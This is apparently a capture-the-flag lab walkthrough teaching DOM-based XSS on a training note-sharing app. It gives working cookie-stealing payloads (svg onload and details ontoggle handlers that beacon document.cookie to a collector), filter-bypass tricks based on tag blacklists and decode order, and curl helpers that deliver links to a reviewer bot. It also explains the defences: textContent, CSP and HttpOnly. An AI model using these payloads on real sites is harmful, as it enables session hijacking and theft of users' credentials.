# Lab 08 — DOM-based XSS · Beginner's Walkthrough

> **App:** "Driftpad", a note sharer with no database — your note rides in the link's
> `#fragment` and is rendered by JavaScript in the reader's browser. Because the page's
> own script reads the URL and writes it into the page unsafely, your note can become
> *code that runs in the reader's browser*.

---

## 1. The idea (in plain words)

**Cross-Site Scripting (XSS)** is when attacker input ends up executing as
HTML/JavaScript in someone's browser.

**DOM-based** XSS is special: the bug is **entirely in client-side JavaScript**. The
server never sees the payload and never reflects it. Instead, a script on the page reads
an untrusted **source** — here `location.hash` (everything after `#` in the URL) — and
passes it to a dangerous **sink** — here `element.innerHTML` — without making it safe.

**The tell:** open your browser's Network tab and load a Driftpad link. The part after
`#` is **never sent to the server** (fragments never are). So this can't be reflected or
stored XSS — the vulnerability lives in the page's own JS.

**Analogy:** the server hands everyone the same blank whiteboard and a marker
(`innerHTML`). A little robot on the board reads whatever you scribbled in the URL and
**copies it onto the board as if it were instructions**. If you scribble a command, the
robot carries it out.

**Why it matters here:** you can't see the flag. It lives in a **reviewer's session
cookie**. You craft a malicious `/view#…` link, get a reviewer to open it (Driftpad has a
"Share with Reviewer" button), and your script — running in the reviewer's browser —
steals their cookie and beacons it to you.

---

## 2. The key technique

1. **Find the source → sink.** Open `/view`, then `/view#test123` and view the page
   source: an inline script reads `location.hash` and does `out.innerHTML = …`. That's a
   DOM-XSS sink.
2. **Prove execution.** `innerHTML` does **not** run a bare `<script>`. Use an element
   whose event handler fires automatically when inserted — `<svg onload=…>` (or
   `<img src=x onerror=…>` in a real browser).
3. **Weaponise:** instead of `alert(1)`, read `document.cookie` and **beacon** it to a
   listener you control — `/collect?c=…` — and read it back in **Activity Monitor** (or
   `GET /api/collected`).
4. **Deliver:** the payload goes in the `#fragment`. Send the link to the reviewer bot
   via **Share with Reviewer** (`POST /api/report`); it opens same-origin links carrying
   its flag cookie.

The exfil payload used throughout. The reviewer runs a real browser, so the innerHTML
sink runs an auto-firing handler like `<svg onload>` (a bare `<script>` set via innerHTML
never executes — a real-browser rule, not a lab quirk); the beacon can be `fetch`, an
`<img>`, or `XMLHttpRequest` — we use `XMLHttpRequest`:

```html
<svg onload="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()"></svg>
```

You put that in a note; Driftpad URL-encodes it into the fragment for you (or encode it
yourself with `encodeURIComponent`).

---

## 3. Setup

- **Browser:** open the lab URL. **Compose** builds a `/view#…` link from your note;
  **Preview** opens it. The `/view` page's inline script is the vulnerable sink (the
  React app is just the chrome).
- **Terminal:** everything is scriptable. The fragment must be URL-encoded.
  ```bash
  URL=http://localhost:PORT       # your instance
  enc() { node -e 'process.stdout.write(encodeURIComponent(process.argv[1]))' "$1"; }
  XHR="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()"
  ```
- **The flag** is the reviewer's session cookie value (`flag=FLAG{…}`). You never see it
  directly — you steal it via the reviewer's browser.

Helper to send a `/view#…` link to the bot and read any leaked flag:

```bash
xss() {  # usage: xss '<payload>'
  frag=$(enc "$1")
  curl -s -o /dev/null -X POST "$URL/api/report" \
       -H 'content-type: application/json' --data "{\"url\":\"/view#$frag\"}"
  curl -s "$URL/api/collected" | grep -oE 'FLAG\{[^}]+\}' | head -1
}
```

---

## 4. LOW — hash written straight to innerHTML

The inline script does `out.innerHTML = decodeURIComponent(location.hash.slice(1))` —
no filtering at all.

**Browser way.** On **Compose**, paste this as your note, then **Send to a reviewer**:
```
<svg onload="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()"></svg>
```
Open **Activity Monitor** — the reviewer's cookie (containing the flag) appears. (Hit
**Preview** first to watch it fire in your *own* browser.)

**Terminal way.**
```bash
xss "<svg onload=\"$XHR\"></svg>"
# -> FLAG{...}
```

**What just happened.** The page's own JavaScript took your fragment and wrote it into the
DOM as HTML. `innerHTML` won't run a bare `<script>`, but an inserted `<svg>` fires its
`onload` immediately — running your JS *with the reviewer's cookies*.

**Lesson.** The bug isn't on the server — it's the client handing untrusted data to
`innerHTML`. Fix DOM XSS at the **sink**.

---

## 5. MEDIUM — a tag blacklist (incomplete)

Now the script strips `<script>` and `<svg>` tags after decoding. Your low payload
disappears (try it — Activity Monitor stays empty).

But a **tag blacklist is never complete** — lots of elements auto-run handlers. `<svg>`
is blocked; `<details>` is not, and its `ontoggle` fires when it opens:

```
<details open ontoggle="…your js…"></details>
```

**Terminal way.**
```bash
xss "<details open ontoggle=\"$XHR\"></details>"
# -> FLAG{...}
```

**What just happened.** The filter blocked the two tags the developer thought of and
missed the dozens they didn't. `<img onerror>`, `<body onload>`, `<details ontoggle>`,
`<marquee onstart>` … the list is effectively endless.

**Lesson.** Blacklisting tags/handlers is a losing game. Don't try to allow "safe HTML"
by removing bad bits — avoid HTML rendering of untrusted data entirely, or use a vetted
sanitizer (DOMPurify).

---

## 6. HIGH — a stronger filter, defeated by encoding order

Now the script strips `<script>`/`<svg>` tags **and** any `on…=` event handler. Both the
low and medium payloads are dead… if you send them plainly.

But look closely at the order of operations in the page source:

```js
var cleaned = raw.replace(/<\/?(?:script|svg)[^>]*>/gi,'').replace(/on\w+\s*=/gi,'');
out.innerHTML = decodeURIComponent(cleaned);   // decode AFTER sanitising
```

It sanitises the **still-URL-encoded** fragment, then `decodeURIComponent`s the result.
So if you **URL-encode your payload**, the filter sees `onload%3D` (not `onload=`) and
leaves it alone — then `decodeURIComponent` turns it back into a live `onload=` at the
sink.

Driftpad already URL-encodes your note into the fragment, so from the **Compose** box the
normal payload just works. By hand, encode it fully:

```bash
# encodeURIComponent turns "=" into %3D, hiding the handler from the filter:
xss "<svg onload=\"$XHR\"></svg>"     # the helper enc()'s it → onload%3D → bypass → FLAG{...}
```

If you instead sent `onload=` **un-encoded**, the filter would strip it — that's the
whole point of the flaw.

**What just happened.** Sanitising and decoding in the wrong order means the check runs on
data that doesn't match its final form. The filter and the sink disagreed about what the
string was.

**Lesson.** Never sanitise before decoding/normalising — validate the value in the exact
form it will be used. And a regex denylist still can't make `innerHTML` safe.

---

## 7. IMPOSSIBLE — why it can't be solved

The secure build does **all** of the following, so there's nothing to detonate:

1. **The sink is `textContent`, not `innerHTML`.** The fragment is inserted as plain
   **text** — the browser never parses it as HTML, so no tag or handler can run. This
   alone kills DOM XSS, regardless of encoding tricks.
2. **A strict Content-Security-Policy** (`script-src 'self'; connect-src 'self'; …`).
   Even if a sink were missed, the browser refuses to run inline/injected script and
   blocks off-origin beacons. Defense-in-depth.
3. **`HttpOnly` on the session cookie.** `document.cookie` can't read the flag from JS at
   all, so cookie theft fails even if script somehow ran.

Try any earlier payload against impossible: your markup shows up as literal text in the
note and the Activity Monitor stays empty.

**The real lesson of the whole lab:** medium and high *still leaked* despite "a filter"
and "encoding." DOM XSS is fixed at the **sink** — hand untrusted data to safe APIs
(`textContent`, `setAttribute` on non-URL attributes, framework binding) instead of
`innerHTML`. CSP and `HttpOnly` are seatbelts, not the fix.

---

## 8. Glossary

- **DOM-based XSS** — the vulnerable data flow is entirely in client-side JS; the server
  never sees or reflects the payload.
- **Source** — where untrusted input enters the JS: `location.hash`, `location.search`,
  `document.referrer`, `postMessage`, etc. Here: `location.hash`.
- **Sink** — the dangerous API the data reaches: `innerHTML`, `document.write`, `eval`,
  `setTimeout(string)`, etc. Here: `innerHTML`.
- **Fragment (`#…`)** — the part of a URL after `#`. It is processed only by the browser
  and is **never sent to the server** — ideal for DOM XSS, invisible to server logs/WAFs.
- **`<svg onload>` / `<img onerror>`** — elements whose event handlers fire on insertion,
  so they execute even though `innerHTML` won't run a bare `<script>`.
- **Beacon / exfiltration** — sending stolen data out via a request you can read
  (`/collect?c=…` here).
- **`textContent`** — inserts a string as text, never HTML — the correct sink for
  untrusted data.
- **`HttpOnly` / CSP** — cookie flag hiding the value from JS / response header limiting
  what scripts/origins run — defense-in-depth around the real fix.
